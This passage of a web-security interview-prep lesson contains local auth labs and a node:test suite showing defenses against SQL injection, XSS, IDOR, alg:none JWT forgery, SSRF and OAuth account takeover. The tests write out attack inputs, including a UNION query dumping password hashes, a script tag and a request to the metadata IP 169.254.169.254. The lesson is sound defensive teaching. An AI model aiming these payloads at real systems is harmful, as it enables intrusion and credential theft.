    body: JSON.stringify({ id: 'u-victim', email: 'victim@fpt.edu.vn', password: 'AttackerPassword!99' }),
  });
  const oauthRes = await fetch(&#96;&#36;{base}/auth/oauth/google&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'victim@fpt.edu.vn' }),
  }).then((r) =&gt; r.json());
  const attackerLogin = await fetch(&#96;&#36;{base}/auth/login&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'victim@fpt.edu.vn', password: 'AttackerPassword!99' }),
  });
  console.log('[D1] Victim Google OAuth merge:', JSON.stringify(oauthRes));
  console.log('[D2] Attacker pre-set password login:', attackerLogin.status, await attackerLogin.text());
} finally {
  server.close();
  db.close();
}</code></pre>

<p>Run <code>node chay/sec-10-4-phong-van/03-auth-session-interview-lab.mjs</code>:</p>
<div class="out">[A] Salted scrypt hashes differ: true | verify h1: true
[B] Hardened Set-Cookie: sid=&lt;redacted&gt;; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
[C1] Before password change /api/me: 200 {"id":"u-an","email":"an@fpt.edu.vn","roleVersion":1}
[C2] Password changed, newRoleVersion: 2
[C3] Old JWT after password change: 401 {"error":"SESSION_REVOKED"}
[C4] Fresh JWT after password change: 200 {"id":"u-an","email":"an@fpt.edu.vn","roleVersion":2}
[D1] Victim Google OAuth merge: {"merged":true,"clearedUnverifiedPassword":true}
[D2] Attacker pre-set password login: 401 {"error":"PASSWORD_LOGIN_DISABLED"}</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — saying "To log out with JWT, the frontend just deletes the token from <code>localStorage</code>."</strong> Deleting a token from the user's browser does <em>nothing</em> to a copy already stolen by an attacker or sitting on another device — that JWT remains valid until <code>exp</code> expires. Always explain the server-side revocation path: revoking refresh tokens in DB/Redis, short access-token TTLs, and a <code>roleVersion</code> / denylist check for password resets, role changes, and forced logouts.</p></div>

<h3>6. Question Bank C &amp; Hands-on Lab (Part 4): Secrets, uploads, supply chain &amp; proving fixes with <code>node:test</code></h3>
<p>Scenario questions test whether you can operate a real production web app safely — not just pass a multiple-choice quiz:</p>
<ol>
<li><strong>"You accidentally pushed <code>.env</code> with your PostgreSQL URL and API keys to a public GitHub repo. What do you do in the next 15 minutes?"</strong><br>
<em>R-E-F-T:</em> <strong>Never stop at <code>git rm .env</code> or <code>git revert</code></strong> — the secret still lives in Git commit history and automated bots scan public commits within seconds. <strong>Step 1:</strong> Immediately rotate/revoke every exposed key and database password. <strong>Step 2:</strong> Check provider audit logs and database access logs for unauthorized usage. <strong>Step 3:</strong> Scrub history (<code>git filter-repo</code>) if needed, add <code>.env</code> to <code>.gitignore</code>, and enable <code>gitleaks</code> + GitHub secret scanning in CI so it cannot happen again (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Lesson 7.2</a>, <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3</a>).</li>
<li><strong>"How would you design a secure file-upload pipeline (avatars, PDFs, videos)?"</strong><br>
<em>R-E-F-T:</em> Enforce file size limits early, check real file content/magic bytes instead of trusting only the extension or client <code>Content-Type</code>, downgrade active web types (<code>HTML</code>/<code>SVG</code>/<code>JS</code>) to <code>application/octet-stream</code> or serve downloads from a separate media domain with <code>Content-Disposition: attachment</code>, generate server-side UUID storage keys bound to the owner (for example, saving each key with <code>user_id</code> in the database and matching the prefix <code>key = uploads/&lt;userId&gt;/...</code> so a client can never choose arbitrary paths or claim another user's object), and verify ownership both when finalizing the upload and in any background cleanup job deleting unused files <em>(architectural example from real projects, not in this lesson's local demos)</em> (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</li>
<li><strong>"<code>npm audit</code> shows 20 vulnerabilities on Friday afternoon right before release. Do you ignore it or block the deploy?"</strong><br>
<em>R-E-F-T:</em> Neither blind panic nor blind ignoring — <strong>triage first</strong>. Separate <code>devDependencies</code> (build/test tools never running in production) from runtime production packages; check whether the vulnerable code path is actually reachable in your app; patch critical/high reachable production issues immediately (verify with tests and lockfile); schedule non-critical updates through Dependabot/Renovate PRs (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>).</li>
<li><strong>"How do you log security events without turning your log files into a data breach?"</strong><br>
<em>R-E-F-T:</em> Log structured JSON events with timestamp, <code>requestId</code>, actor ID, route, status code, and outcome (login failures, <code>401</code>/<code>403</code> spikes, password changes, role updates), while explicitly redacting passwords, <code>Authorization</code> headers, cookies, refresh tokens, and API keys — and alert on anomalous bursts (<a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>).</li>
<li><strong>"How do you stop brute-force and credential-stuffing attacks against your login endpoint?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> An unthrottled <code>POST /auth/login</code> lets bots rapidly guess passwords for one account (brute force) or replay leaked email/password pairs from other breaches (credential stuffing) (<strong>A07:2025 Authentication Failures</strong> &amp; <strong>A06:2025 Insecure Design</strong>). <strong>(E)</strong> Automated scripts send thousands of attempts per minute — rotating IPs to evade IP-only limits — and exploit specific errors like "email not found" vs. "wrong password" to enumerate valid accounts. <strong>(F)</strong> Apply layered rate limiting <strong>by both IP</strong> (reading the real client IP via a trusted proxy behind nginx, never blindly trusting spoofable <code>X-Forwarded-For</code>) <strong>and by account/email</strong>, add exponential backoff or temporary soft lockout, return a <strong>generic error message</strong> (<code>Invalid email or password</code>), and enforce <strong>MFA / passkeys</strong> on sensitive accounts. <strong>(T)</strong> Write an automated test sending 6 consecutive wrong-password logins and asserting the 6th returns <code>429 Too Many Requests</code>, while noting the trade-off that permanent lockouts can be abused to DoS legitimate users (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Lesson 4.4</a>).</li>
</ol>

<p>In an interview, ending an answer with <em>"And I lock each fix with an automated regression test in CI"</em> carries ten times more weight when you have actually written one. Demo 4 runs a 7-test <code>node:test</code> suite covering SQLi, XSS+CSP, IDOR, JWT <code>alg:none</code>, SSRF metadata IP, <code>roleVersion</code> revocation, and OAuth password wipe:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</span>
<span class="tok-comment">// Run with: node --test --test-reporter=spec chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</span>
<span class="tok-comment">// Demonstrates the 7-test security regression suite you can show in an OJT/Junior backend interview.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import net from 'node:net';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18574;
const JWT_SECRET = 'demo-interview-test-suite-secret';
const ALLOWED_HOSTS = new Set(['docs.example.org']);

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT UNIQUE, password_hash TEXT, email_verified INTEGER, role TEXT, role_version INTEGER);
  CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT);
  CREATE TABLE invoices (id TEXT PRIMARY KEY, owner_id TEXT, total INTEGER);
  INSERT INTO books VALUES (1, 'Web Security Essentials');
  INSERT INTO invoices VALUES ('inv-1', 'u-an', 200000), ('inv-2', 'u-binh', 1250000);
&#96;);

function hashPassword(plain) {
  const salt = crypto.randomBytes(16).toString('hex');
  return &#96;scrypt:&#36;{salt}:&#36;{crypto.scryptSync(plain, salt, 32).toString('hex')}&#96;;
}

function verifyPassword(plain, stored) {
  if (!stored) return false;
  const [, salt, hex] = stored.split(':');
  const a = Buffer.from(hex, 'hex');
  const b = crypto.scryptSync(plain, salt, 32);
  return a.length === b.length &amp;&amp; crypto.timingSafeEqual(a, b);
}

function signHs256(payload) {
  const h = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
  const b = Buffer.from(JSON.stringify(payload)).toString('base64url');
  const s = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{h}.&#36;{b}&#96;).digest('base64url');
  return &#96;&#36;{h}.&#36;{b}.&#36;{s}&#96;;
}

function verifyJwt(authHeader) {
  const raw = (authHeader || '').replace(/^Bearer /, '');
  const parts = raw.split('.');
  if (parts.length !== 3 || !parts[2]) return null;
  try {
    const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
    if (header.alg !== 'HS256') return null;
    const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest();
    const provided = Buffer.from(parts[2], 'base64url');
    if (expected.length !== provided.length || !crypto.timingSafeEqual(expected, provided)) return null;
    const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
    const user = db.prepare('SELECT id, role, role_version FROM users WHERE id = ?').get(payload.sub);
    if (!user || payload.rv !== user.role_version) return null;
    return user;
  } catch {
    return null;
  }
}

function escapeHtml(s) {
  return String(s).replaceAll('&amp;', '&amp;amp;').replaceAll('&lt;', '&amp;lt;').replaceAll('&gt;', '&amp;gt;').replaceAll('"', '&amp;quot;').replaceAll("'", '&amp;#39;');
}

db.prepare('INSERT INTO users VALUES (?, ?, ?, 1, ?, 1)').run('u-an', 'an@fpt.edu.vn', hashPassword('AnPass!2026'), 'student');
db.prepare('INSERT INTO users VALUES (?, ?, ?, 0, ?, 1)').run('u-pre', 'pre@fpt.edu.vn', hashPassword('EvilPass!99'), 'student');

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);
  const send = (status, data) =&gt; {
    res.writeHead(status, { 'Content-Type': 'application/json', 'X-Content-Type-Options': 'nosniff' });
    res.end(JSON.stringify(data));
  };
  const body = await new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; { try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); } });
  });

  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/books') {
    const rows = db.prepare('SELECT id, title FROM books WHERE title LIKE ?').all(&#96;%&#36;{url.searchParams.get('q') || ''}%&#96;);
    return send(200, { rows });
  }
  if (req.method === 'GET' &amp;&amp; url.pathname === '/search') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Security-Policy': "default-src 'self'" });
    return res.end(&#96;&lt;h1&gt;&#36;{escapeHtml(url.searchParams.get('term') || '')}&lt;/h1&gt;&#96;);
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/oauth-merge') {
    db.prepare('UPDATE users SET email_verified = 1, password_hash = NULL, role_version = role_version + 1 WHERE email = ? AND email_verified = 0')
      .run(body.email);
    return send(200, { ok: true });
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/login') {
    const u = db.prepare('SELECT * FROM users WHERE email = ?').get(body.email);
    if (!u || !u.email_verified || !u.password_hash || !verifyPassword(body.password, u.password_hash)) {
      return send(401, { error: 'INVALID_CREDENTIALS' });
    }
    return send(200, { token: signHs256({ sub: u.id, rv: u.role_version }) });
  }

  const user = verifyJwt(req.headers.authorization);
  if (!user) return send(401, { error: 'UNAUTHENTICATED' });

  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/invoices/')) {
    const row = db.prepare('SELECT id, total FROM invoices WHERE id = ? AND owner_id = ?').get(url.pathname.split('/').pop(), user.id);
    return row ? send(200, { invoice: row }) : send(404, { error: 'INVOICE_NOT_FOUND' });
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/preview') {
    let parsed;
    try { parsed = new URL(String(body.url || '')); } catch { return send(400, { error: 'INVALID_URL' }); }
    if (parsed.protocol !== 'https:' || net.isIP(parsed.hostname) !== 0 || !ALLOWED_HOSTS.has(parsed.hostname)) {
      return send(400, { error: 'SSRF_BLOCKED' });
    }
    return send(200, { ok: true });
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/change-password') {
    db.prepare('UPDATE users SET password_hash = ?, role_version = role_version + 1 WHERE id = ?').run(hashPassword(body.newPassword), user.id);
    return send(200, { ok: true });
  }
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/me') return send(200, { id: user.id });
  send(404, { error: 'NOT_FOUND' });
});

test.before(async () =&gt; { await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r)); });
test.after(() =&gt; { server.close(); db.close(); });

const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;
const anToken = () =&gt; signHs256({ sub: 'u-an', rv: 1 });

test('INT-01: Parameterized query blocks UNION SQL injection', async () =&gt; {
  const q = encodeURIComponent("' UNION SELECT email, password_hash FROM users --");
  const res = await fetch(&#96;&#36;{base}/api/books?q=&#36;{q}&#96;).then((r) =&gt; r.json());
  assert.deepEqual(res.rows, []);
});

test('INT-02: Reflected XSS is HTML-escaped and paired with CSP header', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/search?term=&#36;{encodeURIComponent('&lt;script&gt;alert(1)&lt;/script&gt;')}&#96;);
  const html = await res.text();
  assert.equal(html, '&lt;h1&gt;&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;&lt;/h1&gt;');
  assert.equal(res.headers.get('content-security-policy'), "default-src 'self'");
});

test('INT-03: IDOR blocked when u-an requests u-binh invoice inv-2', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/invoices/inv-2&#96;, { headers: { Authorization: &#96;Bearer &#36;{anToken()}&#96; } });
  assert.equal(res.status, 404);
});

test('INT-04: Forged JWT with alg:none is rejected with 401', async () =&gt; {
  const h = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url');
  const b = Buffer.from(JSON.stringify({ sub: 'u-an', rv: 1 })).toString('base64url');
  const res = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{h}.&#36;{b}.&#96; } });
  assert.equal(res.status, 401);
});

test('INT-05: SSRF to cloud metadata IP 169.254.169.254 is blocked with 400', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/preview&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{anToken()}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: 'http://169.254.169.254/latest/meta-data/' }),
  });
  assert.equal(res.status, 400);
});

test('INT-06: Password change bumps roleVersion and revokes old JWT immediately', async () =&gt; {
  const oldTok = anToken();
  const ch = await fetch(&#96;&#36;{base}/auth/change-password&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{oldTok}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ newPassword: 'AnNewPass!2026' }),
  });
  assert.equal(ch.status, 200);
  const res = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{oldTok}&#96; } });
  assert.equal(res.status, 401);
});

test('INT-07: OAuth merge onto unverified account wipes pre-registered attacker password', async () =&gt; {
  await fetch(&#96;&#36;{base}/auth/oauth-merge&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'pre@fpt.edu.vn' }),
  });
  const login = await fetch(&#96;&#36;{base}/auth/login&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'pre@fpt.edu.vn', password: 'EvilPass!99' }),
  });
  assert.equal(login.status, 401);
});</code></pre>

<p>Run <code>node --test --test-reporter=spec chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</code>:</p>
<div class="out">✔ INT-01: Parameterized query blocks UNION SQL injection (17.846791ms)
✔ INT-02: Reflected XSS is HTML-escaped and paired with CSP header (1.967333ms)
✔ INT-03: IDOR blocked when u-an requests u-binh invoice inv-2 (3.230375ms)
✔ INT-04: Forged JWT with alg:none is rejected with 401 (2.456083ms)
✔ INT-05: SSRF to cloud metadata IP 169.254.169.254 is blocked with 400 (4.190416ms)
✔ INT-06: Password change bumps roleVersion and revokes old JWT immediately (42.248458ms)
✔ INT-07: OAuth merge onto unverified account wipes pre-registered attacker password (5.167625ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 226.778084</div>

<p>Whenever an interviewer places a fresh code snippet or whiteboard diagram in front of you, run your eyes through these <strong>6 mental interview checkpoints</strong> in order so you never miss the hidden bug:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Authentication &amp; Token Hygiene</div><div class="lz-nsub">Is the route authenticated? Is JWT algorithm pinned, signature verified in constant time, and session/<code>roleVersion</code> revocable?</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Per-Record Authorization (IDOR &amp; RBAC)</div><div class="lz-nsub">Does the query scope by <code>owner_id = req.user.id</code> or verify an explicit server-side role — never trusting a client-supplied <code>userId</code> or <code>role</code>?</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Input &amp; Output Boundaries (SQLi / XSS / Mass Assignment)</div><div class="lz-nsub">Are SQL queries parameterized, HTML outputs escaped + CSP-protected, and incoming JSON bodies allow-listed instead of spread raw?</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Browser Defenses (Cookies, CSRF &amp; CORS)</div><div class="lz-nsub">Are cookies <code>HttpOnly; Secure; SameSite=Lax</code>? Are state-changing cookie routes CSRF-protected? Is CORS restricted to explicit origins?</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Outbound Calls, Uploads &amp; Secrets</div><div class="lz-nsub">Are outbound URLs allow-listed (SSRF), uploaded files normalized and key-owned, and secrets kept out of Git and frontend bundles?</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Failure Mode, Logging &amp; Regression Tests</div><div class="lz-nsub">Does the code fail closed (deny on error), avoid logging tokens/passwords, and lock the fix with an automated test?</div></div></div>
</div>

<h3>7. Weak or incomplete interview answers vs. strong answers that win offers</h3>
<p>Many candidates fail security rounds not because they know nothing, but because they repeat popular half-fixes. Compare the weak answer on the left with the interview-winning answer on the right:</p>

<table>
<thead>
<tr><th>Weak / incomplete answer (common red flag)</th><th>Why interviewers push back</th><th>Strong answer (senior mindset)</th></tr>
</thead>
<tbody>
<tr><td>"To stop SQL injection, I strip single quotes and keywords like <code>SELECT</code> or <code>DROP</code> with regex."</td><td>Easy to bypass with numeric fields, case/comment tricks, or encodings; breaks legitimate inputs like <code>O'Brien</code>.</td><td>"Use parameterized queries / prepared statements (or safe ORM bindings) so SQL structure and user data never mix."</td></tr>
<tr><td>"To prevent IDOR, I switch integer IDs to random UUIDs."</td><td>UUIDs are obfuscation, not authorization — once leaked in logs, emails, or shared links, anyone can still access the record.</td><td>"Enforce per-record ownership on the server (<code>WHERE id = ? AND owner_id = req.user.id</code>); UUIDs are only an extra layer."</td></tr>
<tr><td>"I store passwords hashed with SHA-256."</td><td>SHA-256 is designed to be blazingly fast; modern GPUs crack billions of unsalted/fast hashes per second.</td><td>"Use a slow password hash with a cost factor and a unique random salt per user: prefer memory-hard <code>Argon2id</code> or <code>scrypt</code>; <code>bcrypt</code> (cost &ge; 12) is also acceptable and widely used."</td></tr>
<tr><td>"I store JWT in <code>localStorage</code> and delete it on logout."</td><td>Any XSS steals <code>localStorage</code> immediately, and deleting on the client does not revoke a stolen JWT.</td><td>"Prefer <code>HttpOnly; Secure; SameSite=Lax</code> cookies + CSRF protection, short TTLs, revocable refresh tokens, and a <code>roleVersion</code> check."</td></tr>
<tr><td>"CORS stops hackers from hitting our backend API."</td><td>CORS is a browser-only policy; <code>curl</code> and scripts ignore it completely.</td><td>"CORS only controls which browser origins can read responses; server-side AuthN/AuthZ enforces API access."</td></tr>
<tr><td>"I pushed <code>.env</code> to GitHub by mistake, so I ran <code>git revert</code>."</td><td>The secret remains visible in Git history and bots harvest public commits almost immediately.</td><td>"Rotate/revoke every exposed key first, check audit logs, then clean history and add <code>gitleaks</code> to CI."</td></tr>
<tr><td>"We hid the Delete button in React for normal users."</td><td>Anyone can send <code>DELETE /api/posts/12</code> via DevTools or <code>curl</code>.</td><td>"Hiding UI is UX only; enforce RBAC and ownership checks inside the backend route and database layer."</td></tr>
</tbody>
</table>

<h3>8. On the Spring Boot / Java side — and advanced follow-up probes</h3>
<p>If you interview for a Java / <strong>Spring Boot 3 + Spring Security 6</strong> backend role (<a href="/courses/spring-boot">Spring Boot course</a>), interviewers ask the exact same security principles translated into Spring concepts. Quick Java annotation note: <code>@Configuration</code> marks a setup class that registers Spring beans; <code>@EnableMethodSecurity</code> turns on method-level annotations like <code>@PreAuthorize</code>; and <code>SecurityFilterChain</code> defines the HTTP security pipeline (CORS, CSRF, headers, and route rules) for every incoming request.</p>
<p><em>(The Java snippet below is illustrative — not executed in this Node.js environment — and demonstrates the standard Spring Security 6 answers interviewers expect for stateless APIs, password hashing, headers, and method-level authorization.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// src/main/java/com/labshop/security/SecurityInterviewConfig.java</span>
package com.labshop.security;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.Customizer;
import org.springframework.security.config.annotation.method.configuration.EnableMethodSecurity;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.http.SessionCreationPolicy;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.security.crypto.password.PasswordEncoder;
import org.springframework.security.web.SecurityFilterChain;

@Configuration
@EnableMethodSecurity
public class SecurityInterviewConfig {

  @Bean
  public PasswordEncoder passwordEncoder() {
    <span class="tok-comment">// Slow, salted password hashing (Argon2PasswordEncoder is also supported in Spring Security 6)</span>
    return new BCryptPasswordEncoder(12);
  }

  @Bean
  public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
    return http
        <span class="tok-comment">// Disable CSRF ONLY for truly stateless Bearer-token APIs; KEEP CSRF enabled for cookie sessions!</span>
        .csrf(csrf -&gt; csrf.disable())
        .sessionManagement(sm -&gt; sm.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .headers(headers -&gt; headers
            .contentSecurityPolicy(csp -&gt; csp.policyDirectives("default-src 'self'"))
            .frameOptions(frame -&gt; frame.deny()))
        .authorizeHttpRequests(auth -&gt; auth
            .requestMatchers("/api/health", "/auth/login").permitAll()
            .requestMatchers("/api/admin/**").hasRole("ADMIN")
            .anyRequest().authenticated())
        .oauth2ResourceServer(oauth2 -&gt; oauth2.jwt(Customizer.withDefaults()))
        .build();
  }
}</code></pre>

<p><strong>Three Spring Boot security interview questions to keep sharp:</strong> (1) <em>"When is <code>csrf.disable()</code> safe?"</em> — Only when authentication uses non-cookie headers like <code>Authorization: Bearer</code>; if you store JWT or session IDs in cookies, keep CSRF protection enabled! (2) <em>"Can Spring Data JPA still suffer from SQL/JPQL injection?"</em> — Named parameters (<code>@Query("SELECT u FROM User u WHERE u.email = :email")</code>) are safe, but concatenating user strings into <code>EntityManager.createQuery("... " + input)</code> or native SQL re-introduces injection. (3) <em>"How do you stop IDOR in Spring?"</em> — Scope repository queries with <code>findByIdAndOwnerId(id, jwt.getSubject())</code> or enforce ownership via <code>@PreAuthorize</code>.</p>

<p><strong>Three advanced follow-up probes interviewers use to test deeper engineering maturity:</strong></p>
<ol>
<li><strong>JWT algorithm confusion (<code>RS256</code> &rarr; <code>HS256</code>):</strong> If a server uses asymmetric RSA (<code>RS256</code>) to sign tokens with a private key and verifies with the public key, a buggy verifier that trusts the token's <code>alg</code> header can be tricked into treating the publicly known RSA public key as an HMAC-SHA256 symmetric secret! <em>Fix:</em> always pin the exact expected algorithm list in your JWT verifier (<code>algorithms: ['RS256']</code>) and never trust <code>header.alg</code>.</li>
<li><strong>Timing side-channel attacks on secret comparisons:</strong> Comparing two secrets with <code>token === expected</code> returns <code>false</code> at the first mismatching character, leaking tiny timing differences that statistical probes can exploit over many requests. <em>Fix:</em> compare equal-length byte buffers with <code>crypto.timingSafeEqual</code> (Node) or <code>MessageDigest.isEqual</code> (Java).</li>
<li><strong>Second-order (stored) vulnerabilities:</strong> Input is stored safely in PostgreSQL today, then concatenated into an admin CSV export, cron deletion command, or raw SQL report tomorrow. Always treat database columns originally filled by users as untrusted at the sink where they are consumed (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Lesson 10.3</a>).</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Trap — bluffing when you do not know a specific CVE, header syntax, or cryptographic detail.</strong> In a security interview, confidently inventing a broken defense (like saying "MD5 with two rounds is fine" or "HTTPS stops CSRF") is a much bigger red flag than admitting a gap. Senior interviewers respect an honest, structured response: state the core risk principle you recognize, say plainly what detail you would verify in OWASP Cheat Sheets before shipping, and explain how you would test it locally.</p></div>

<h3>How companies do it</h3>
<p>When hiring managers and senior backend engineers interview OJT interns and junior developers, they are not looking for a full-time penetration tester — they score candidates on practical engineering judgment:</p>
<ul>
<li><strong>What gets an immediate pass (OJT / Junior bar):</strong> Clearly explains SQLi, XSS, IDOR, password hashing, and keeping secrets out of Git; avoids major red flags (never suggests plain-text passwords, client-only validation, or ignoring auth on API routes); communicates calmly using structured points (like R-E-F-T).</li>
<li><strong>What makes you stand out above other candidates:</strong> Mentions OWASP Top 10:2025 updates naturally, spots subtle business-logic or revocation flaws in live code review, connects theory to a real bug you reproduced and fixed in a project (STAR-S), and shows automated security regression tests (<code>node:test</code> / JUnit) in your GitHub portfolio (<a href="/courses/interview-prep">IT Interview Prep course</a>).</li>
<li><strong>English vocabulary tip for technical interviews:</strong> You do not need poetic English to pass an English or bilingual tech interview (<a href="/courses/tieng-anh-ky-thuat-di-lam">Technical English at Work course</a>). Short, concrete subject-verb-object sentences — <em>"The root cause is string concatenation. An attacker can dump the users table. We fix it with parameterized queries and a regression test."</em> — are clearer and stronger than long, tangled grammar.</li>
</ul>
<div class="callout warn"><strong>Mini-scenario — how a PR review blocks a missing <code>owner_id</code> check in 5 steps:</strong>
<ol>
<li><strong>PR opened:</strong> A junior developer adds <code>GET /api/orders/:id</code> with <code>authMiddleware</code> and <code>SELECT * FROM orders WHERE id = &#36;1</code>.</li>
<li><strong>Reviewer traces data flow:</strong> The senior reviewer checks where <code>req.params.id</code> goes and notices <code>req.user.id</code> is never used to scope ownership (IDOR — A01:2025).</li>
<li><strong>Request Changes:</strong> The reviewer blocks the PR with one clear comment: <em>"Authenticated User A can read User B's order by swapping <code>:id</code>. Add <code>AND owner_id = &#36;2</code> and a negative test."</em></li>
<li><strong>Fix &amp; regression test:</strong> The author updates the query to <code>WHERE id = &#36;1 AND owner_id = &#36;2</code> (returning <code>404</code> on mismatch) and adds a <code>node:test</code> proving User A gets <code>404</code> on User B's order.</li>
<li><strong>CI green &amp; merged:</strong> Automated checks pass in GitHub Actions, the reviewer approves, and the fix ships without ever reaching production — the exact day-to-day habit hiring teams test for.</li>
</ol>
</div>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"Our entire web app runs over HTTPS (TLS). Doesn't HTTPS already protect us from SQL injection, XSS, and CSRF?"</strong><br>
<em>Short answer:</em> No. HTTPS only encrypts traffic in transit between the browser and your server, stopping network eavesdropping and man-in-the-middle tampering on Wi-Fi. An attacker's SQLi payload, XSS script, or forged CSRF request simply travels safely inside the encrypted HTTPS tunnel and is decrypted by your server or browser — each of those requires application-layer defenses (parameterized queries, output escaping/CSP, and SameSite/CSRF tokens).</li>
<li><strong>"React escapes JSX values like <code>{userInput}</code> automatically. Does that mean a React/Next.js app is immune to XSS?"</strong><br>
<em>Short answer:</em> No. React's auto-escaping protects normal text nodes, but XSS still enters through <code>dangerouslySetInnerHTML</code>, unvalidated <code>href="javascript:..."</code> links, unsanitized Markdown/rich-text renderers, unsafe SSR script serialization, or active HTML/SVG files uploaded to the same origin. We still sanitize rich HTML, validate URL schemes, enforce CSP, and store session tokens in <code>HttpOnly</code> cookies.</li>
<li><strong>"Suppose I ask you about a security vulnerability or header you have never heard of during this interview. How would you respond?"</strong><br>
<em>Short answer:</em> I will not guess or bluff. First, I will ask a quick clarifying question about the context and reason from first principles (trust boundary, attacker goal, data flow). Then I will state honestly what I need to double-check in the official OWASP Cheat Sheet Series or framework docs, and explain how I would reproduce and verify the defense with an automated test before merging.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run all four local interview demos in order: <code>node chay/sec-10-4-phong-van/01-live-coding-audit-vuln.mjs</code>, <code>node chay/sec-10-4-phong-van/02-live-coding-audit-fixed.mjs</code>, <code>node chay/sec-10-4-phong-van/03-auth-session-interview-lab.mjs</code>, and <code>node --test --test-reporter=spec chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</code>. Before looking at Demo 2, try pointing out all 5 bugs in Demo 1 out loud in under 3 minutes using R-E-F-T.</li>
<li>Make a local copy of <code>chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</code> and add an 8th test <code>INT-08</code> verifying a constant-time internal header check (<code>X-Internal-Token</code> checked with <code>crypto.timingSafeEqual</code>) or verifying that an invalid JWT algorithm like <code>HS512</code> is rejected with <code>401</code>.</li>
<li>Pick one vulnerability from Question Bank A and one from Question Bank B, set a 60-second timer on your phone, and speak your R-E-F-T answer aloud (once in Vietnamese, once in simple English sentences). Notice where you hesitate and tighten those lines.</li>
